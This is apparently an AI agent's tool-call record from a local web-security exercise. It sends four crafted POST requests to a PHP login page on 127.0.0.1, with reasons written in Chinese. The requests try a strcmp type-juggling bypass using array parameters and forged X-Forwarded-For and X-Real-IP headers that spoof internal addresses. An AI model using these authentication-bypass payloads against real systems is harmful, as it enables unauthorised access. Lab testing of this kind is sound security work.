# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"pass_array","params":{"body":"username=admin\u0026password[]=x","headers":{"Content-Type":"application/x-www-form-urlencoded"},"max-body-size":600,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php"},"reason":"password 传数组触发 strcmp 类型绕过","tool_name":"do_http_request"},{"identifier":"both_array","params":{"body":"username[]=admin\u0026password[]=x","headers":{"Content-Type":"application/x-www-form-urlencoded"},"max-body-size":600,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php"},"reason":"双字段数组绕过","tool_name":"do_http_request"},{"identifier":"xff_localhost","params":{"form":{"password":"x","username":"admin"},"headers":{"X-Forwarded-For":"127.0.0.1"},"max-body-size":600,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php"},"reason":"伪造内部 IP 头","tool_name":"do_http_request"},{"identifier":"xff_internal","params":{"form":{"password":"x","username":"admin"},"headers":{"X-Forwarded-For":"10.0.0.1","X-Real-IP":"10.0.0.1"},"max-body-size":600,"method":"POST","timeout":10,"url":"http://127.0.0.1:32999/index.php"},"reason":"伪造内网 IP 头组合","tool_name":"do_http_request"}],"identifier":"array_and_ip_bypass"}
```

